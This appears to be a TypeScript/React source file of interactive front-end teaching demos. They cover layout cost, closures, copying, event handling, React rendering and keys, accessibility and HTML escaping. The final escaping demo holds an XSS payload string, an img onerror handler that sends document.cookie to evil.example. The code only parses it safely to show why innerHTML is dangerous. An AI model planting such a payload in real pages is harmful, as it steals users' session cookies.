"use client";
import { memo, useState, type ReactNode } from "react";
import { flushSync } from "react-dom";
import { createRoot } from "react-dom/client";
import { Bench } from "@/components/perf";
import { useMine } from "@/components/story";
import { copyUser, loop, pages, search } from "@/content/front/fe";

const ms = (n: number) => `${n < 10 ? n.toFixed(1) : Math.round(n)} ms`;
/** A place in the page that nobody sees, but that the browser has to lay out. */
function hidden<T>(work: (box: HTMLElement) => T): T {
  const box = document.createElement("div");
  box.style.cssText = "position:absolute;left:0;top:0;width:300px;height:300px;overflow:hidden;visibility:hidden;contain:strict";
  document.body.append(box);
  try { return work(box); } finally { box.remove(); }
}

/** Changes the width of 1,000 boxes. Reading a size after a change forces the browser to calculate the layout. */
const widths = (mixed: boolean) => hidden((box) => {
  const all = Array.from({ length: 1000 }, (_, i) => { const d = document.createElement("div"); d.textContent = `Row ${i}`; box.append(d); return d; });
  void box.offsetHeight;
  const t = performance.now();
  if (mixed) for (const d of all) d.style.width = `${Math.max(50, d.offsetWidth - 10)}px`;
  else { const now = all.map((d) => d.offsetWidth); all.forEach((d, i) => { d.style.width = `${Math.max(50, now[i]! - 10)}px`; }); }
  void box.offsetHeight;
  return performance.now() - t;
});
export const LayoutBench = ({ k }: { k: string }) => <Bench k={k} column="time" note="1,000 real elements, measured in your browser. Both variants have the same result on the screen."
  runs={[{ name: "Read, write, read, write", run: () => ms(widths(true)) }, { name: "Read all, then write all", run: () => ms(widths(false)) }]} />;

export const LoopVarBench = ({ k }: { k: string }) => <Bench k={k} column="the functions see" note="for (... i = 0; i < 3; i++) jobs.push(() => seen.push(i)), and all jobs run afterwards."
  runs={[{ name: "with var", run: () => loop("var") }, { name: "with let", run: () => loop("let") }]} />;
export const CopyBench = ({ k }: { k: string }) => <Bench k={k} column="the original afterwards" note="The original is Ada, Bern. In the copy, the name becomes Bo and the city Rome."
  runs={[{ name: "copy = user", run: () => copyUser("=") }, { name: "copy = { ...user }", run: () => copyUser("spread") }, { name: "structuredClone(user)", run: () => copyUser("structuredClone") }]} />;

/** Real events in a tree of elements: page > card > button. */
function click(stop: boolean, capture: boolean) {
  const log: string[] = [], [page, card, button] = ["page", "card", "button"].map((name) => { const e = document.createElement(name === "button" ? "button" : "div"); e.addEventListener("click", (x) => { log.push(name); if (stop && name === "card") x.stopPropagation(); }, capture); return e; });
  page!.append(card!); card!.append(button!);
  button!.click();
  return log.join(", ");
}
export const EventBench = ({ k }: { k: string }) => <Bench k={k} column="order of the handlers" note="A button in a card in a page. Each has a click handler, and the button is clicked."
  runs={[{ name: "Normal", run: () => click(false, false) }, { name: "stopPropagation in the card", run: () => click(true, false) }, { name: "With { capture: true }", run: () => click(false, true) }]} />;
function rows(delegated: boolean) {
  const list = document.createElement("ul"), hit: string[] = [];
  const add = (name: string) => { const li = document.createElement("li"); li.dataset.id = name; li.innerHTML = "<button>Delete</button>"; list.append(li); return li; };
  const old = add("old");
  if (delegated) list.addEventListener("click", (e) => { const li = (e.target as Element).closest("li"); if (li) hit.push(li.dataset.id!); });
  else for (const li of list.children) li.addEventListener("click", () => hit.push((li as HTMLElement).dataset.id!));
  const late = add("new");
  old.querySelector("button")!.click(); late.querySelector("button")!.click();
  return hit.join(", ");
}
export const DelegateBench = ({ k }: { k: string }) => <Bench k={k} column="rows that react" note="A list with one row. The handlers are added, then a second row appears. Both buttons are clicked."
  runs={[{ name: "A handler for each row", run: () => rows(false) }, { name: "One handler on the list", run: () => rows(true) }]} />;

/** A flex row whose text is too long. The global style of this app sets min-width to 0, so the usual value is set here. */
export function Overflow({ k }: { k: string }) {
  const { done } = useMine(k);
  const [small, set] = useState<boolean>();
  const row = (min: "auto" | 0) => <div style={{ display: "flex", gap: 10, alignItems: "center", width: 270, maxWidth: "100%", overflow: "hidden", border: "2px solid var(--line)", borderRadius: 10, padding: 10 }}>
    <b style={{ flex: "none" }}>PDF</b>
    <span style={{ flex: "1 1 auto", minWidth: min, overflow: min === 0 ? "hidden" : "visible", textOverflow: "ellipsis", whiteSpace: "nowrap" }}>annual-report-2026-final-version-3-signed.pdf</span>
    <b style={{ flex: "none" }} className="bad">Delete</b>
  </div>;
  return <div className="panel" data-press>
    <div className="row"><button aria-pressed={small === false} onClick={() => { set(false); done(); }}>flex: 1</button><button aria-pressed={small === true} onClick={() => { set(true); done(); }}>flex: 1, min-width: 0</button></div>
    {small !== undefined && row(small ? 0 : "auto")}
    <p className="small">A row in a file list: type, name, and the button to delete.</p>
  </div>;
}

/** Real React trees, mounted out of sight. Counts how often a row is rendered while ten letters are typed. */
let count = 0;
const Row = ({ n }: { n: number }) => { count++; return <li>{n}</li>; };
const Quiet = memo(Row);
const numbers = Array.from({ length: 200 }, (_, i) => i);
const List = ({ as: As }: { as: typeof Row }) => <ul>{numbers.map((n) => <As key={n} n={n} />)}</ul>;
type Typing = { ready: (type: (text: string) => void) => void };
const Whole = ({ ready, as }: Typing & { as: typeof Row }) => { const [text, set] = useState(""); ready(set); return <div>{text}<List as={as} /></div>; };
const Field = ({ ready }: Typing) => { const [text, set] = useState(""); ready(set); return <span>{text}</span>; };
function renders(tree: (ready: Typing["ready"]) => ReactNode) {
  const root = createRoot(document.createElement("div"));
  let type: (text: string) => void = () => {};
  flushSync(() => root.render(tree((f) => { type = f; })));
  count = 0;
  for (let i = 1; i <= 10; i++) flushSync(() => type("a".repeat(i)));
  root.unmount();
  return count.toLocaleString("en");
}
export const RenderBench = ({ k }: { k: string }) => <Bench k={k} column="rows rendered" note="Real React components: an input above a list with 200 rows. Ten letters are typed. The rows never change."
  runs={[{ name: "State above the list", run: () => renders((ready) => <Whole ready={ready} as={Row} />) }, { name: "Rows with memo", run: () => renders((ready) => <Whole ready={ready} as={Quiet as unknown as typeof Row} />) }, { name: "State in the input", run: () => renders((ready) => <div><Field ready={ready} /><List as={Row} /></div>) }]} />;

/** Rows with their own state. With the index as key, the state stays at the place and not with the person. */
function Note({ name }: { name: string }) {
  const [note] = useState(`note for ${name}`);
  return <li><b>{name}</b>: {note}</li>;
}
const people = [{ id: 11, name: "Anna" }, { id: 12, name: "Ben" }, { id: 13, name: "Cem" }];
export function Keys({ k }: { k: string }) {
  const { done } = useMine(k);
  const [by, choose] = useState<"index" | "id">("index");
  const [list, set] = useState(people);
  const [round, next] = useState(0);
  const start = (x: "index" | "id") => { choose(x); set(people); next(round + 1); };
  return <div className="panel" data-press>
    <div className="row">{(["index", "id"] as const).map((x) => <button key={x} aria-pressed={by === x} onClick={() => start(x)}>{x === "index" ? "key={index}" : "key={person.id}"}</button>)}
      <button className="go" disabled={list.length < 3} onClick={() => { set(list.slice(1)); done(); }}>Remove Anna</button></div>
    <ul key={round} aria-live="polite">{list.map((p, i) => <Note key={by === "index" ? i : p.id} name={p.name} />)}</ul>
    <p className="small">Real React. Each row keeps its note in its own state. Remove Anna with both kinds of keys.</p>
  </div>;
}

export const SearchBench = ({ k }: { k: string }) => <Bench k={k} column="shown at the end, requests" note="Somebody types be, ber, bern within 120 ms. The answers take 260, 120 and 50 ms. Real timers."
  runs={([["Show every answer", "show every answer"], ["Ignore old answers", "ignore old answers"], ["Wait 100 ms, ignore old ones", "wait, then cancel"]] as const).map(([name, m]) => ({ name, run: async () => { const r = await search(m); return `results for "${r.shown}", ${r.requests}`; } }))} />;
export const PageBench = ({ k }: { k: string }) => <Bench k={k} column="visible / usable" note="Calculated with example times: 100 ms to the server, 200 ms for the data, 600 ms to load and run the JavaScript."
  runs={Object.entries(pages).map(([name, p]) => ({ name, run: () => `${p.see} ms / ${p.use} ms` }))} />;

const listTime = (n: number) => hidden((box) => {
  const t = performance.now();
  const ul = document.createElement("ul");
  for (let i = 0; i < n; i++) { const li = document.createElement("li"), b = document.createElement("b"); b.textContent = `Order ${i}`; li.append(b, ` ${i * 7} euros`); ul.append(li); }
  box.append(ul);
  void ul.offsetHeight;
  return performance.now() - t;
});
export const ListBench = ({ k }: { k: string }) => <Bench k={k} column="create and lay out" note="Real elements in your browser, without React. The screen shows about 20 rows at a time."
  runs={[{ name: "20,000 rows", run: () => ms(listTime(20_000)) }, { name: "40 visible rows", run: () => ms(listTime(40)) }]} />;

/** What the keyboard and a screen reader get from three things that look the same. */
const control = (html: string) => {
  const box = document.createElement("div"); box.innerHTML = html; document.body.append(box);
  const before = document.activeElement as HTMLElement | null, e = box.firstElementChild as HTMLElement;
  e.focus({ preventScroll: true });
  const reach = document.activeElement === e, native = e.tagName === "BUTTON";
  box.remove(); before?.focus?.({ preventScroll: true });
  return `${reach ? "yes" : "no"} / ${native || e.getAttribute("role") === "button" ? "button" : "nothing"} / ${native ? "yes" : "no"}`;
};
export const ControlBench = ({ k }: { k: string }) => <Bench k={k} column="keyboard focus / announced as / Enter and Space work" note="The focus is really tested in your browser. All three can look exactly the same."
  runs={[{ name: "<div onClick>", run: () => control("<div>Pay</div>") }, { name: "<div role=\"button\" tabIndex={0}>", run: () => control("<div role=button tabindex=0>Pay</div>") }, { name: "<button>", run: () => control("<button>Pay</button>") }]} />;

/** A comment that contains HTML. The template element parses it without running anything. */
const comment = "Nice shop! <img src=x onerror=\"fetch('https://evil.example/?c=' + document.cookie)\">";
const scripts = (fill: (e: HTMLTemplateElement) => void) => { const t = document.createElement("template"); fill(t); const n = [...t.content.querySelectorAll("*")].filter((e) => [...e.attributes].some((a) => a.name.startsWith("on"))).length; return n ? `${n} element that runs code` : "only text"; };
export const EscapeBench = ({ k }: { k: string }) => <Bench k={k} column="the page contains" note="The comment is Nice shop! followed by an img tag with an onerror handler. It is only parsed here, nothing runs."
  runs={[{ name: "innerHTML = comment", run: () => scripts((t) => { t.innerHTML = comment; }) }, { name: "textContent = comment", run: () => scripts((t) => { t.content.append(document.createTextNode(comment)); }) }, { name: "React: {comment}", run: () => { const div = document.createElement("div"); const root = createRoot(div); flushSync(() => root.render(<p>{comment}</p>)); const html = div.innerHTML; root.unmount(); return scripts((t) => { t.innerHTML = html; }); } }]} />;
